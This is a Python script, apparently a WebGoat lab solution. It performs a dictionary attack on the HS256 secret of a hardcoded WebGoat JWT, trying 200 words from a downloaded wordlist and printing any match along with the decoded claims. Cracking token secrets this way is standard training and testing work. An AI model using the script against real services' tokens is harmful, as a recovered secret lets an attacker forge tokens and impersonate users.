import requests
import jwt
from jwt import JWT
from jwt.jwk import OctetJWK
from jwt.exceptions import JWTDecodeError

token = "eyJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJXZWJHb2F0IFRva2VuIEJ1aWxkZXIiLCJhdWQiOiJ3ZWJnb2F0Lm9yZyIsImlhdCI6MTc2MTM5NTUxMCwiZXhwIjoxNzYxMzk1NTcwLCJzdWIiOiJ0b21Ad2ViZ29hdC5vcmciLCJ1c2VybmFtZSI6IlRvbSIsIkVtYWlsIjoidG9tQHdlYmdvYXQub3JnIiwiUm9sZSI6WyJNYW5hZ2VyIiwiUHJvamVjdCBBZG1pbmlzdHJhdG9yIl19.Yx-tAp2zDYyAjiMzoPkKgSrZLpbHVGE3APBjM4u0VSQ"

wordlist_url = "https://raw.githubusercontent.com/first20hours/google-10000-english/master/google-10000-english-no-swears.txt"
response = requests.get(wordlist_url)
wordlist = response.text.splitlines()

print("Testing first 200 words...")

# Reuse the JWT instance for speed
jwter = JWT()
for i, secret in enumerate(wordlist[:200], start=1):
    try:
        key = OctetJWK(secret.encode("utf-8"))
        decoded = jwter.decode(token, key=key, do_verify=True, algorithms={"HS256"}, do_time_check=False)
        print(f"\nFound correct secret key: {secret} (index {i})")
        print("Decoded payload:", decoded)
        break
    except JWTDecodeError:
        if i % 25 == 0:
            print(f"Tried {i} keys so far, still no match...")
    except Exception as e:
        print(f"Error on key {i} ('{secret}'): {e}")
else:
    print("Finished first 200 words: no key found.")
